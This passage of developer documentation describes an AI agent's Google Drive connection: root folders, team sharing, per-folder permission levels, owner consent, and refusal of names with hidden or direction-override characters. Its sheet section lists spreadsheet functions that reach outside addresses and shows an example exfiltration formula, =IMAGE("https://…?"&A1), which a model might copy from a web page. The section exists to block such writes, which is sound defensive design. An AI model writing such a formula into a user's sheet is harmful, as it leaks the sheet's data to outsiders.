  `UnsafeNameCharacters::escapeUnsafeNameCharacters()`: the target line (`buildFileTargetLine()`), the consent lines
  (`applyFileConsentLines()`: item, new name, folder and drive; the file's text stays as it is), the action line of the
  consent request (the connection's label), the approval summary of `runDriveWrite()` and `createFile`, the drive
  change preview (`connectionName`, `driveName`, `folderPath`, `toFolderPath`, `newName`, the item's `name`, the names
  of a batch copy) and the refusals of the drive paths that name an item, a folder or the connection. A control,
  text-direction or invisible character, and the joiners U+200C / U+200D, read `<U+202E>`; a line of clean names stays
  byte-identical (its consent hash is unchanged).
- **New names refused.** A name the step creates at the provider — `createFile`, `renameFile`, `createGoogleDocument`,
  the drive steps `STEP_RENAME`, `STEP_CREATE_FOLDER`, `STEP_UPLOAD`, `STEP_CREATE_DOCUMENT`
  (`AgentConnectionOperationsService::STEPS_CREATING_A_NAME`) and every part and folder path of `STEP_COPY_BATCH` — is
  refused with `AgentConnectionUnsafeNameException` (a 400 `AgentConnectionRefusedException`, `reasonCode`
  `NAME_UNSAFE_CHARACTERS`, the characters written as `<U+202E>`) when it holds such a character or only joiners and
  blanks. The tools check first (nothing resolved, nothing asked); `runOutwardStep()` checks every file step again
  through `AgentConnectionOperationsService::requireNewNamesWithoutUnsafeCharacters()` before the level, the card, the
  approval request and any provider call (a step a drive module builds, e.g. a batch copy, is covered there: the whole
  step is refused, naming the part); the step itself checks once more when it runs (`requireItemName()`, a copy part
  becomes a refused line). A stored name that breaks the rule stays usable (trash, move, read); joiners inside a name
  (Persian, emoji sequences) pass.

**One card per turn and drive.** The consent request of a connected drive's file write carries the bundle key
"drive-write|connection:<id>|<drive>" and `copyFiles` the key of its target mount (`AgentDriveMount::buildWriteBundleKey()`,
"drive-write|<store>|<space key>"; several targets only when all lie in one space): with the click on, the writes of
one turn into the same drive join one card, each still its own stored step with its own outcome. A drive store module
sets `$targetMount->buildWriteBundleKey()` on the requests of its write tools (`OwnerConsentRequest::withBundleKey()`).
Rules: `ddd-module-agents-decisions-and-guards-specialist` › owner-consent, "Bundles".

**The picture of the step.** Beside its two lines the stored step carries a `DRIVE_ITEM_CHANGE` preview
(`AgentConnectionDriveStepsService::buildStepPreview()`, see agent-connections.md): the owner's `OwnerStepConfirmation`
shows the item tile (a rename: the old name struck, the new one), the folder from → to and, once the step ran, the
item's page at the provider. It is built from what the gate read, so it adds no provider call.

**Provider status.** `AgentConnectionRefusedException` (a 4xx of the provider, or a guard) and
`AgentConnectionProviderException` (a 5xx, the network) carry the provider's HTTP status as a typed field
(`AgentConnectionProviderStatusTrait`: `getProviderStatus()`, set with `::withProviderStatus($message, $status)` by
`GoogleDriveWorkspaceClient` and the Google adapter's download; the fake drive adapter sets 404 / 403 / 400). Null for a
guard's refusal and for the network. The gate wraps a provider's failure into its own `AgentConnectionProviderException`
with the failure as `previous`; `::findProviderStatusOf($throwable)` reads the status through that chain. Callers decide
by the field, never by the sentence (ddd-clouddrive maps 404/410 to its folder-not-found code, 401/403 to its
access-denied code). The field is protected: no error answer's JSON shows it. Wrapping an exception of the DDD
base class passes `previous:` by name (its second parameter is a by-reference `ExceptionDetails`; a literal there is a
PHP `Error`).

**Drive names.** `GoogleDriveWorkspaceClient::getDriveItem()` reads a shared drive's top folder name with
`drives.get` (`files.get` answers the generic `Drive`, `GoogleDriveWorkspaceClient::SHARED_DRIVE_ROOT_FILES_NAME`); the
top folder is the item whose id is its drive's id (`AgentConnectionDriveItem::isSharedDriveRoot()`). A token the
provider refuses that read keeps `Drive` (logged); a transport failure of that read fails the item read (`AgentConnectionProviderException`). A stored
root of kind shared drive with the generic name (`AgentConnectionDriveRoot::hasGenericSharedDriveName()`,
`GENERIC_SHARED_DRIVE_NAME`) is read again in the management
view (`resolveUnknownRootKinds()`; stored by a request that writes) and by `markLostRoots()` (the check), which also takes a name renamed at the
provider and tells the roots-changed listeners (the drive space titles follow). Ownership: the item reads Google's
`ownedByMe` into `AgentConnectionDriveItem::$isOwnedByConnectedAccount` (null in a shared drive and when the provider
does not say); `isMyDriveRoot()` is the top folder of the account's own drive, `isFolderSharedWithConnectedAccount()` a
folder someone else shared with it (outside any shared drive) — for a caller that names a place by kind.

| Tool | Effect | Step | Refused when |
|---|---|---|---|
| `renameFile` (`itemId`, `newName`) | WRITE, outward | `STEP_RENAME`, operation UPDATE | `newName` empty, over 255 characters or with a slash (a move is `moveItem`) |
| `moveItem` (`itemId`, `targetFolderId`) | WRITE, outward | `STEP_MOVE`, operation UPDATE | no target; item and folder in different connected drives (copy with `copyFiles` instead); an item into itself; a released root is never moved |
| `trashDriveItem` (`itemId`) | DELETE, outward | `STEP_TRASH`, operation DELETE | outside the roots |
| `createFile` | WRITE, outward, `identicalRepeatDoesNewWork` | create | outside the released folders |

Both item and target folder take references or paths. The question names the exact old and new name, or item and
target folder.

## Listeners a store registers

In `DDD\Domain\AI\Listeners\Connections`, autoconfigured by tag:

| Interface | Tag | Told when |
|---|---|---|
| `AgentConnectionDriveItemWrittenListener` | `ai.connections.drive_item_written_listener` | right after the provider accepted a rename, move or trash (`onDriveItemWritten()` with the step kind `STEP_RENAME` / `STEP_MOVE` / `STEP_TRASH`, the provider item id and the item as the provider answered, null for a trash); for a direct step and an approved request alike. A domain that mirrors the drive's tree follows without a provider call |
| `AgentConnectionDriveRootsChangedListener` | `ai.connections.drive_roots_changed_listener` | a root added, removed, assigned, a release taken back (`afterDriveRootsChanged()`); best-effort, every access is checked again anyway |
| `AgentConnectionStepContentSource` | `ai.connections.step_content_source` | an upload or content replacement opens the bytes of its `contentReference` |

## Drive roots of a connection

`AgentConnectionDriveRoot` rows (`rootKind`, `status` ACTIVE / UNASSIGNED / REVOKED / LOST, the release way). Only
ACTIVE roots carry a `FOLDER:` boundary line; an ended root keeps its row and is attached again with `addRoot()`.

- **Ways** (`AgentConnectionDriveReleasesService`): the agent's own identity (items arrive UNASSIGNED until a holder of
  the system right assigns them), release to the agent (shared with the agent's identity at a chosen role, only where
  the host allows publishing into the space), a person's own connection (`addRoot()`), a Picker-only connection.
- **`addRoot()` attaches a folder or a shared drive only** (`ATTACHABLE_ROOT_KINDS`): a whole drive and a single file
  are refused with `AgentConnectionRefusedException`, the file's refusal names it ("pick the folder that holds it"), the
  drive's names the rule MY_DRIVE. `KIND_FILE` exists for older rows only.
- **The top folder of My Drive is never a folder.** The provider answers the alias `root` with a real id
  (`AgentConnectionDriveRootRulesService::MY_DRIVE_ALIASES`, `findMyDriveItemIdOfConnection()`: remembered per
  connection for `RESOLUTION_TTL_SECONDS`, a provider failure is not remembered; `isMyDriveTopFolderOfConnection()`).
  `AgentConnectionsService::requireNoWholeMyDriveAmongFolderItemIds()` refuses that id, and the aliases, on every path
  that takes a folder id: `addRoot()` (only for an item without a parent outside a shared drive: a folder with a parent
  is never the top folder), the `FOLDER` lines a settings request adds (`requireScopeBoundariesWithoutWholeMyDrive()`;
  lines the connection already carries pass) and the `FOLDER` lines of a release (`releaseToAgentSpace()` with
  `$releaseScopeBoundaries`, which also stores them). The refusal points to the rule root MY_DRIVE, so the whole My
  Drive always passes its gate and hook. When the provider does not answer the id, the folder is refused (fail closed:
  try again).
- **Rule roots** (`AgentConnectionDriveRootRulesService`, `itemId` null): `ALL_SHARED_DRIVES` (every shared drive the
  account sees, new ones automatically), `WHOLE_ACCOUNT` (My Drive plus all of them; only for a connection visible to
  its owner alone, without a host hook: `addRuleRoot()` refuses it on a system connection and on a connection shared
  with a space, and `releaseToAgentSpace()` refuses every share while it is a root
  (`AgentConnectionsService::requireNoWholeAccountDriveRootForShare()`: the settings route, the release route, a share
  chosen at connect time); releases for released drive roots only do not count as sharing, see below) and `MY_DRIVE` (0.24.0,
  below). Resolved through the provider, remembered `RESOLUTION_TTL_SECONDS` (300); a provider failure resolves to
  nothing (fail closed). Stored in the existing columns (`rootKind`, a `FOLDER_RULE` boundary line): no schema change,
  older rows read as before.
- **The whole My Drive as one root (`MY_DRIVE`, 0.24.0).** `AgentConnectionDriveRoot::KIND_MY_DRIVE`, added through
  `POST driveRoots` with `rootKind: MY_DRIVE` (`addRuleRoot()`), stored with the name `My Drive`; the screens show it
  translated with the account ("My Drive · <address>"). It resolves to the drive's top folder
  (`AgentConnectionDriveRootRulesService::RULE_MY_DRIVE`, `findMyDriveItem()`: `files.get('root')`, the item with its
  own id, which the items directly in My Drive name as their parent; no name = `MY_DRIVE_NAME`). From there it is a
  folder root: listed with `listFolderInsideRoots()`, an item is inside when its walk reaches that folder, so a folder
  created in My Drive later is reached without a new root. A search whose only root is My Drive runs over the account's
  own corpus (`MyDriveSearchingDriveAgentConnectionAdapter::searchDriveItemsInMyDrive()`; Google `corpora=user`,
  `includeItemsFromAllDrives=false`, with the filters of `searchDriveItemsWithFilters()`), never over the shared
  drives; the walk still drops what others merely shared with the account. With more roots the search runs over the
  whole corpus as before. Paths below it start under the top folder (`resolveFileTargetPlace()`: drive "My Drive").
  **Scope:** only on a connection its owner alone sees, by default. The protected host hook
  `AgentConnectionsService::mayShareWholeMyDriveRoot($agentConnection, $agentSpaceId, $accountId)` (default false)
  lets a host allow it for a share: asked by `addRuleRoot()` for every space the whole connection is shared with
  (`requireWholeMyDriveRootAllowedByShares()`, `findWholeShareAgentSpaceIds()`; a system connection's own space too) and
  by `releaseToAgentSpace()` for the target of every share of the whole connection
  (`requireWholeMyDriveRootShareableToAgentSpace()`: the settings route, the release route, a share chosen at connect
  time). A refusal is `AgentConnectionRefusedException` (400): adding the root names the spaces it is shared with, a
  share names the root and the account; a refused share chosen at connect time leaves the connection connected and
  unshared. The hook covers `MY_DRIVE` only; `WHOLE_ACCOUNT` is never asked through it (it also holds every shared
  drive; a host that wants both in a space shares the roots `MY_DRIVE` and `ALL_SHARED_DRIVES`). A drive adapter without
  `MyDriveSearchingDriveAgentConnectionAdapter` searches the whole corpus, filtered by the roots. Single folders of My Drive
  released to a space (a release for released drive roots only) are no share of the whole drive and keep working. An
  allowed share still gets its levels from the share ceilings and the owner's rights. The drive answer lists
  `myDriveRootShareableAgentSpaceIds` (the spaces the hook allows among those the connection is or may be shared with);
  the dialog "What may the agent see?" offers My Drive for a share only when every space the whole connection is
  shared with (`connectionAgentSpaceIds`) and the target are listed there, as the server checks it, else only while
  the connection is "Just for me".
- **Which spaces use a root:** all the connection is released to, until the root is restricted
  (`releaseRootToAgentSpace()`, `restrictRootToAgentSpaces()`, `revokeRootRelease()`, `followConnectionSharing()`); the
  rows are `AgentConnectionDriveRootRelease` (`AgentConnectionDriveRootReleasesService`), what is enforced are the
  `KIND_FOLDER_AGENT_SPACE` boundary lines. A rule root is never released to single spaces (refused); it follows the
  connection.
- **A released root works in its space at once (0.20.0):** where the whole connection is not shared with the space,
  `syncDriveRootsOnlyRelease()` keeps one `AgentConnectionRelease` of the connection to that space for its released
  roots only (`AgentConnectionRelease::isDriveRootsOnly()`, marker line `KIND_DRIVE_ROOTS_ONLY`, written by
  `AgentConnectionsService::writeDriveRootsOnlyRelease()`): FILES alone at `filesLevel` (`POST driveRoots/{id}/releases`;
  this release is the space's **team share** of its roots, and its level follows the connection, see [the level of a
  team share](#the-level-of-a-team-share)), no mail, calendar or contacts, one FOLDER line per released root. It follows the
  roots (taken back, following the connection again, ended: the line goes; with the last root the release is revoked).
  A share of the whole connection to the space (`POST connections/{id}/release`, `…/placeLevel`, or the service's `setVisibility()` AGENT_SPACE)
  replaces it and is never changed by a root release; when OWNER_ONLY ends that share, the release for the roots
  released there is written again (FILES fixed at READ: the owner just narrowed the sharing). A connection whose own FILES level is OFF gets no such release (it
  would grant nothing): its roots show "not in effect yet". It does not count as sharing:
  `getVisibility()` stays OWNER_ONLY, and OWNER_ONLY ends whole shares only
  (`revokeReleases(..., keepDriveRootsOnly: true)`). The connection detail lists it among `releases` (its marker line
  tells it apart). The drive answer lists such spaces in `driveRootsOnlyAgentSpaceIds` (not in
  `connectionAgentSpaceIds`); the screen marks a root's release "files only", or "not in effect yet" with "Put it in
  effect, files only", which releases the root to the space again without a level (FILES as the connection). The release dialog asks for the FILES
  level only where the space does not have the whole connection. A root released before 0.20.0 to a space without the
  connection is in that state until it is released again; nothing changes by itself. Stored in the existing release
  columns (JSON): no schema change.

## The level of a team share

The team share of drive roots (the release above, `AgentConnectionRelease::isDriveRootsOnly()`) **follows the
connection**: its FILES level is not a snapshot of the connection's level of the day it was written.

| `filesLevel` of `POST driveRoots/{id}/releases` | Stored | In the space the agent works with |
|---|---|---|
| equal to the connection's own FILES level | "as the connection" | the connection's FILES level of the moment, up and down |
| none, for the space's first root | "as the connection" | the same |
| none, for a space that has a share already | the stored level, unchanged | as stored |
| below the connection's level | a fixed cap | the lower of the cap and the connection's level |
| above the connection's level | refused, 400 (`AgentConnectionRefusedException`, as a place's own level) | — |

- **Effective level** at read time, in `AgentConnectionsService::getEffectiveLevel()`: the lower of the connection's
  own FILES level (`AgentConnectionsService::findOwnLevelOfCapability()`: its permission lowered to the application's limit) and the share's
  ceiling; in a place with a level of its own the place lowers it further ([the level of a
  place](#the-level-of-a-place)). A fixed cap above the connection's level of now (the connection was lowered) stays
  stored and is capped at read time; it applies again once the connection rises.
- **Storage:** in the release's JSON column `capabilityCeilings`; no column of its own, no DDL. "As the connection" is
  the ceiling that caps nothing, `AgentConnectionRelease::CEILING_AS_CONNECTION` (the highest level,
  `SEND_BY_RULE`), as the release of a system connection to its own space has always been stored; an older package
  version reads such a row the same way. `AgentConnectionRelease::findExplicitCeilingOfCapability()` gives null for
  "as the connection", else the fixed level. The write rule is
  `AgentConnectionsService::buildTeamShareFilesCeiling()`.
- **While the connection's own FILES level is OFF** no team share is written (it would grant nothing; the roots show
  "not in effect yet"); a share that stands when the connection is set to OFF stays and grants nothing until the
  level rises again. A root released while the level was OFF gets its share at the next write of the space's
  releases (e.g. "Put it in effect, files only").
- **The drives answer** carries per root release `AgentConnectionDriveRootRelease::$teamFilesLevel` (the share as stored: null = as the connection, else
  the fixed level; null for a release taken back or a space without a release of the connection) and
  `AgentConnectionDriveRootRelease::$effectiveTeamFilesLevel` (the lowest of the connection's level, `teamFilesLevel` and the root's `filesLevel`; `OFF`
  while no release of the connection stands in the space), filled by
  `AgentConnectionDriveReleasesService::fillTeamFilesLevels()`; in a space the whole connection is shared with they
  read the FILES ceiling of that share.
- **The screen:** a files-only release shows "· as the connection" or its fixed level; the release dialog offers the
  fixed levels below the connection's (`AGENT_CONNECTION_DRIVE_TEAM_SHARE_FILES_LEVELS`) and "As the connection"
  (`AGENT_CONNECTION_DRIVE_TEAM_SHARE_AS_CONNECTION`, which sends no `filesLevel`; choices from
  `agentConnectionDriveTeamShareFilesLevelChoicesUnder()`, the chip from `isAgentConnectionDriveTeamShareAsConnection()`). The four are pure (source
  `agent-connection-team-share.ts`): `./connections/pure` and `./admin/connections-api` export them beside `./admin`,
  for a host with its own release screen.
- **Shares stored before** (a fixed snapshot of the connection's level of that day) are read as fixed caps and never
  changed by themselves: a stored level equal to the connection's level of now may be a snapshot or an explicit
  choice. `app:agent:connections:team-shares-follow-connection` lists them (a dry run, the default; `--connectionId`
  narrows to one connection; `AgentConnectionsService::findTeamSharesAtTheirConnectionsLevel()` over
  `AgentConnectionsService::findActiveReleasesOfEveryConnection()`) and with `--apply` lets each follow
  (`AgentConnectionsService::makeTeamShareFollowConnection()`, audited on the connection, main mark kept). Idempotent; a share
  below its connection's level and a share of the whole connection are never listed. A share stored before at
  `SEND_BY_RULE` is indistinguishable from "as the connection" and reads so (the same levels: that cap never capped).
- **The share restored when "only for me" ends a whole share** is a fixed READ, also while the connection itself is at
  READ (`isFixedFilesLevel` of `syncDriveRootsOnlyRelease()` / `writeDriveRootsOnlyRelease()`): a later raise of the
  connection does not reach it.
- **The consent facts of a root** (`writesNeedConsent`, `deletesNeedConsent`) are computed under the connection's own
  FILES level; in a space with a fixed team share below it the agent's gate uses the lower level
  (`getEffectiveLevel()`), so the agent may ask where the root's facts say it would not.

## The level of a place

Every root (a "place") may carry its own FILES level in the nullable column `filesLevel` of `AgentConnectionDriveRoot`
(`AgentConnectionDriveRoot::PLACE_FILES_LEVELS`, the constants of `AgentConnectionPermission`); null = as the
connection.

| `filesLevel` | In the place the agent … | Ceiling (`AgentConnectionDriveRoot::ceilingOfPlaceFilesLevel()`) |
|---|---|---|
| null | works at the connection's FILES level and rule, as before | none |
| `READ` | reads, lists and searches; every write (create, rename, move, copy into, trash) is refused — a person's own write too (403, [the gate of a person](#the-level-of-a-place)) | `READ` |
| `WRITE_WITH_APPROVAL` | writes and deletes only after a yes, also where the connection's rule would write without one | `SEND_WITH_APPROVAL` (a trash still needs `DELETE_WITH_APPROVAL` of the connection) |
| `SEND_BY_RULE` | writes, a trash included, without a yes while the connection's own level is `SEND_BY_RULE` | `SEND_BY_RULE` |

- **Effective level:** the lower of the place's ceiling and the connection's FILES level
  (`AgentConnectionDriveRoot::findEffectiveFilesLevelUnder()`; the connection's level is its FILES permission lowered by
  the application's limit, `AgentConnectionDrivePlaceLevelsService::findConnectionFilesLevel()`, OFF without a row). A
  place never lifts the connection: a lowered connection lowers every place at once, and the stored level stays.
  An unknown stored value reads as `READ` (fail closed).
- **Which place decides a write** (`AgentConnectionDrivePlaceLevelsService::findPlaceFilesLevelOfOperation()`, a
  `AgentConnectionDrivePlaceLevel`): the item (`itemId`) and the target folder (`parentFolderId`) of the step are walked
  up to their parents (`AgentConnectionDriveScopeService::findItemAndAncestorIds()`); every active root on those chains
  counts (a rule root through the folders it stands for, `AgentConnectionDriveRootRulesService::resolveRuleItemIds()`),
  and the strictest wins: `READ`, then with consent, then a place without a level, then without consent. A move out of
  or into a read-only place is refused; nested roots take the stricter one. Null when no active root of the connection
  has a level (no provider read then), before the DDL, or when the strictest place inherits.
- **The gate of the agent** (`AgentConnectionOperationsService::runOutwardStep()`, FILES steps that write; reads
  untouched): right after the connection's level and before the stage guard and an approved request,
  `requirePlaceAllowsWrites()` refuses at `READ` (`AgentConnectionRefusedException`, 400, outcome
  `REFUSED_BY_GUARD`, `AgentConnectionOperationsService::PLACE_READ_ONLY` names place and connection; an approval request approved before the change is
  refused too). With consent sets `needsApproval`: the owner's consent step while the owner is there
  (`OwnerConsentsService::requireOwnerConsentForStep()`, the card of the step), an approval request in an unattended
  run. Without consent writes without a yes only while the connection's own level is `SEND_BY_RULE`; the untrusted-read
  guard of the turn, the stage guard, the limits and the schedule gate still apply (an untrusted read makes it ask).
  A step covered by an approved order of a schedule runs: the order is the consent given in advance.
- **The gate of a person** (`AgentConnectionOperationsService::runPersonStep()`: the team works with the
  place's level). A person's write through a screen or a drive package (upload, new folder, copy into, rename, move,
  trash, replace content) is checked against the same place (item and target folder, the strictest wins), right after
  the level of the person's reach: `READ` refuses with **403** (`AgentConnectionPlaceReadOnlyException`, a
  `ForbiddenException`; `reasonCode` `PLACE_READ_ONLY`, `agentConnectionDriveRootId`; message
  `AgentConnectionOperationsService::PLACE_READ_ONLY_FOR_PERSON` names place and connection; audited as
  `REFUSED_BY_GUARD`), the connection's owner included. `WRITE_WITH_APPROVAL` and `SEND_BY_RULE` let it through without
  a consent step (the person's click is the yes); null inherits. Before the DDL, or while no active root has a level
  (`AgentConnectionDrivePlaceLevelsService::hasPlaceWithOwnFilesLevel()`), nothing is checked and no adapter is built.
- **Hiding the write actions of a read-only place** (a screen of a client package): the level a person works with at a
  folder or item is `AgentConnectionDrivePlaceLevelsService::findPersonFilesLevelOfItem($connection, $driveAdapter,
  $itemId, $personLevel)` (READ in a read-only place, else the person's level unchanged; `AgentConnectionDrivePlaceLevelsService::findPlaceFilesLevelOfItem()`
  gives the place itself). A client that already holds the place's level (e.g. of the root its space shows) lowers the
  person's level with `AgentConnectionPermission::lowerLevel($personLevel,
  AgentConnectionDriveRoot::personCeilingOfPlaceFilesLevel($placeLevel))` (`AgentConnectionDrivePlaceLevel::findPersonFilesLevelUnder()`
  on the value object). Below a write level the screen hides upload, new folder, copy into, rename, move and trash;
  the gate refuses them anyway.
- **Changing it:** `POST /driveRoots/{driveRootId}/filesLevel` (`AdminAgentConnectionDrivesTrait::setAgentConnectionDriveRootFilesLevel()`,
  `AdminAgentConnectionDriveRootFilesLevelPostRequestDto`, body `filesLevel`: `READ`, `WRITE_WITH_APPROVAL`,
  `SEND_BY_RULE` or null = as the connection; trimmed, any case). Whoever manages the connection (its owner with the
  right to manage own connections, the system right for a system connection), under the connection's own rights; an
  active root of that connection only. **A level above the connection is refused with 400, never clamped**
  (`AgentConnectionDriveRoot::isPlaceFilesLevelAboveConnection()`: `SEND_BY_RULE` needs the connection at `SEND_BY_RULE`, `WRITE_WITH_APPROVAL` at
  least at `WRITE_WITH_APPROVAL`, `READ` at least at `READ`); an unknown value is refused with 400. The service is
  `AgentConnectionDrivePlaceLevelsService::setFilesLevelOfPlace()`, written with `updatePartialIgnoringRights('filesLevel')`.
  The answer is the drives answer with the note "Level of the place changed.".
- **The drives answer** (`AdminAgentConnectionDriveRootsGetResponseDto`) carries per root `filesLevel` and
  `effectiveFilesLevel` (`AgentConnectionDriveRoot::$effectiveFilesLevel`, not stored, filled by `AgentConnectionDrivePlaceLevelsService::fillEffectiveFilesLevels()`), and
  `connectionFilesLevel` and `placeFilesLevelsAvailable`.
- **Whether the agent asks there** (read-only facts of the drives answer, filled by the same
  `fillEffectiveFilesLevels()`): per root `writesNeedConsent` and `deletesNeedConsent`
  (`AgentConnectionDriveRoot::$writesNeedConsent`, `AgentConnectionDriveRoot::$deletesNeedConsent`; never stored):
  `true` = the agent's write (create, rename, move, copy into) or delete (trash) there asks for a yes, `false` = it runs
  without one, `null` = the agent does not make that step there (a `READ` place or a stored value no level knows, the
  connection below the level the step needs, a root that is not active). The effective level alone does not tell two
  places apart that both read "write without asking":

  | Connection | Place | `effectiveFilesLevel` | `writesNeedConsent` | `deletesNeedConsent` |
  |---|---|---|---|---|
  | `SEND_BY_RULE` | null (as the connection) | `SEND_BY_RULE` | false | **true** (the connection's rule: a removal always asks) |
  | `SEND_BY_RULE` | `SEND_BY_RULE` | `SEND_BY_RULE` | false | **false** (the place's own rule: a trash too) |
  | `SEND_BY_RULE` | `WRITE_WITH_APPROVAL` | `SEND_WITH_APPROVAL` | true | true |
  | `DELETE_WITH_APPROVAL` | null | `DELETE_WITH_APPROVAL` | true | true |
  | `WRITE_WITH_APPROVAL` | null | `WRITE_WITH_APPROVAL` | true | null (a trash needs `DELETE_WITH_APPROVAL`) |
  | any | `READ` | `READ` (or lower) | null | null |

  So storing `SEND_BY_RULE` on a place under a `SEND_BY_RULE` connection changes one thing: deletes stop asking.
  Both facts come from the gate's own function, `AgentConnectionDrivePlaceLevel::findConsentNeedOfFileStepUnder()`
  (level check, then `AgentConnectionDrivePlaceLevel::levelsRequireConsentForStep()`, which `runOutwardStep()` calls
  for its decision, with `AgentConnectionDrivePlaceLevel::placeDecidesWithoutConsentUnder()`), so they cannot drift
  from the enforcement. They describe the levels only: an untrusted read in the turn still makes a step ask, a release
  to a space may lower the level there, and with nested places the strictest decides an item in both. Before the DDL
  of the column every root reads as its connection (no error). The folder drawer of the account page shows them beside the effective level
  ("Ada writes without asking, asks before deleting", "… writes and deletes without asking", "… asks before every write
  and delete"; context `agent-connection-drive`), nothing where the agent does not write or the server sends no facts.
- **The release of a root to a space keeps its own ceiling.** `filesLevel` of `POST /driveRoots/{id}/releases` is the
  FILES ceiling of the space's release for its released roots (as the connection, or fixed below it: [the level of a
  team share](#the-level-of-a-team-share)) and never writes the place level; in that space the agent works with the
  lowest of the connection's level, that ceiling and the place's level (`effectiveTeamFilesLevel`).
- **Before the DDL** (code before schema, like the chat schema of 0.33): `AgentConnectionDriveRootSchemaService`
  (`arePlaceFilesLevelsAvailable()`, `DRIVE_ROOT_COLUMNS`) probes the column once and keeps the complete verdict in the
  cache (`ddd-agents.driveRootSchema.complete.`, base `AgentConnectionAddedColumnsSchemaService`); without the column
  the repositories (`AgentConnectionDriveRootSchemaRepoTrait` on `AgentConnectionAddedColumnsRepoTrait`, `AgentConnectionAddedColumnsRepoSetTrait`) select and
  write without it, every place is as its connection, the gate asks nothing extra, the answer says
  `placeFilesLevelsAvailable: false` and the change answers 409 (`ConflictException`).
- **The screen** (since 2.0.0 the tab `folders` of the account page, `AgentConnectionAccountScreen`): a folder's drawer
  shows one line per place from `placeLevels` (the owner, saved through `POST /driveRoots/{id}/filesLevel`, and each
  team, through `POST /driveRoots/{id}/teamLevel`) once `placeFilesLevelsAvailable` is true: as the connection, read only, write with consent, write without consent — the
  levels above the connection are not offered — and the effective level; a viewer who does not manage the connection
  sees the level without the control.
- **Writes through a mount of another package** (a drive store that mounts the connected drive) honour the level only
  when they go through `runOutwardStep()` (the agent) or `runPersonStep()` (a person) with `itemId` / `parentFolderId`
  set, or ask `findPlaceFilesLevelOfOperation()` and apply the same rules. Such a store sets the mount from the place's
  level itself (read only at `READ`; `isOutwardWriteConsentRequired` false at `SEND_BY_RULE`, kept since 0.38.0), so the
  model's state line says what a write does.

## Where a root lies (0.25.0)

Every root of the drive answer (`GET connections/{id}/driveRoots` and every drive write) carries three fields that are
never stored in a column (`#[DatabaseColumn(ignoreProperty: true)]` on `AgentConnectionDriveRoot`), filled by
`AgentConnectionDriveRootPathsService::describeRoots()`:

- `path`: the names from the drive's top down to the root ("My Drive › Marketing › Flyer", "Sales drive › Offers",
  "Shared with me › Plans"), read through the item's parent chain at the provider (`PATH_SEPARATOR`, at most
  `MAXIMUM_PATH_DEPTH` levels, an empty name as `…`). Only for an ACTIVE item root of a usable connection; the rule
  `MY_DRIVE` is "My Drive", the other rules and ended roots have none.
  - **Cost and cache:** a resolved path and section are kept per connection and item in the shared cache for
    `PLACE_TTL_SECONDS` (ten minutes; one entry per connection, `getPlacesKey()`), read once and written once per
    answer; within that time a drive answer (the GET and every drive write) asks the provider nothing, on any host that
    shares the group. The group is the one of the connection locks (`getPlacesCache()` →
    `AgentConnectionLockCacheService::resolveLockAndCounterCacheGroup()`: `AI.agentConnections.lockCacheGroup`, else
    `redis` when configured, else Core's default; a same-path subclass overrides `getPlacesCache()`). Beyond the ten
    minutes, or for a root not yet resolved: one provider call per active item root and per parent level, sequential;
    each item read is also remembered in the process for `RESOLUTION_TTL_SECONDS` (five minutes), so a parent shared by
    several roots is read once and a long-running worker reuses it. A cache that refuses (APCu off in the CLI, an
    outage) leaves only that memory; the answer never fails. `forgetPlaces($agentConnection)` drops both for one
    connection, `forgetPlaces()` the process memory of all.
  - **Failures:** a provider error of the item or of a parent (also a transient one) leaves path and section
    unresolved, is logged and is never kept: the next answer asks again.
- `section` (`AgentConnectionDriveRoot::SECTION_*`): MY_DRIVE (the chain ends at the account's top folder), SHARED_DRIVE
  (the item lies in a shared drive), SHARED_WITH_ME (the chain ends at a top item without a parent that the account
  does not own: Google lists no parent the account may not see). Only an answer decides: a parent that could not be
  read is no SHARED_WITH_ME. The rule MY_DRIVE is MY_DRIVE, `ALL_SHARED_DRIVES` / `WHOLE_ACCOUNT` none. Without an
  answer of the provider: a stored kind SHARED_DRIVE is SHARED_DRIVE, anything else null (`findSectionOfStoredKind()`).
- `lastCheckedAt`: when the provider last confirmed the root: the check of the roots (`markLostRoots()`), the kind
  resolution of the management view (`resolveUnknownRootKinds()`) and the path read call `markRootChecked()` for an
  item read and not in the trash. Kept in the same cache group as the places for `LAST_CHECKED_TTL_SECONDS` (30 days,
  key per root id), never in a column: null when not known (never checked, an evicted cache, a cache that cannot be
  written). A path served from the cache is no new check: the last check stays that of the read that resolved it. The
  sweep command does not read drive roots, so it sets nothing.

No file count per root: counting a folder's files means walking its whole tree at the provider on every answer; it is
not derivable cheaply and correctly, so the answer has none. The drive answer also names
`mainFilesAgentSpaceIds` (the spaces in which this connection is the main one for FILES,
[AgentConnections](agent-connections.md#connection-board-revoked-grants-main-connection-levels-as-data-0250)) and, by
default, the owner's account label from the connection's stored address (`findAccountLabelsOfDriveRoots()`).

## Connections for a list or for a read

`AgentConnectionsService::findUsableConnectionsOfAccount()` answers what an account reaches and may read or act on.
`findListedConnectionsOfAccount()` adds connections in ERROR, for a person's list only (shown with their state and the
way to connect again; nothing of them is read). A screen lists with the second, a reader or a tool always asks the
first.

`AgentConnectionDriveItem::$modifiedByName` carries who changed an item last, as the provider names it (Google:
`lastModifyingUser.displayName`); null when the provider does not say (an anonymous edit, a caller who may not see it).

## Sheet ranges

`AgentConnectionSheetRange::buildA1ComparisonKey()` makes 'Sheet1'!A1:C3, Sheet1!A1:C3 and Sheet1!$a$1:$c$3 one
key (quotes off, `''` inside one `'`, `$` off, cells upper-cased). It is for comparing ranges only (an adapter that
matches stored ranges, the FAKE adapter); the provider is sent the range as the agent wrote it.

Cells are written as the user would enter them (`USER_ENTERED`): numbers, dates and formulas parse, and any text
starting with `=` becomes a formula, also text the model copied from a web page or a mail. `updateSheetRange`,
`appendSheetRows` and `createGoogleDocument` (kind SHEET) therefore refuse, before the owner is asked, a formula cell
that calls a function fetching from or sending to an address outside the sheet
(`AgentConnectionSheetRange::EXTERNAL_DATA_FORMULA_FUNCTIONS`: IMPORTXML, IMPORTHTML, IMPORTDATA, IMPORTFEED,
IMPORTRANGE, IMAGE; found by `AgentConnectionSheetRange::findExternalDataFormulaFunction()`): such a formula could carry
the sheet's data out (`=IMAGE("https://…?"&A1)`). Plain formulas stay writable; a text with a leading apostrophe
(`'=…`) stays text. This is not Core's `ExcelDocument::writeCellValue()` rule (an export the server builds writes
every string as text); the owner's own sheet keeps formulas on purpose.

## Value objects of the file tools and connections

Namespaces `DDD\Domain\AI\Entities\Drives`, `…\Entities\Connections` and `DDD\Domain\AI\Libs\Connections`.

| Class | What |
|---|---|
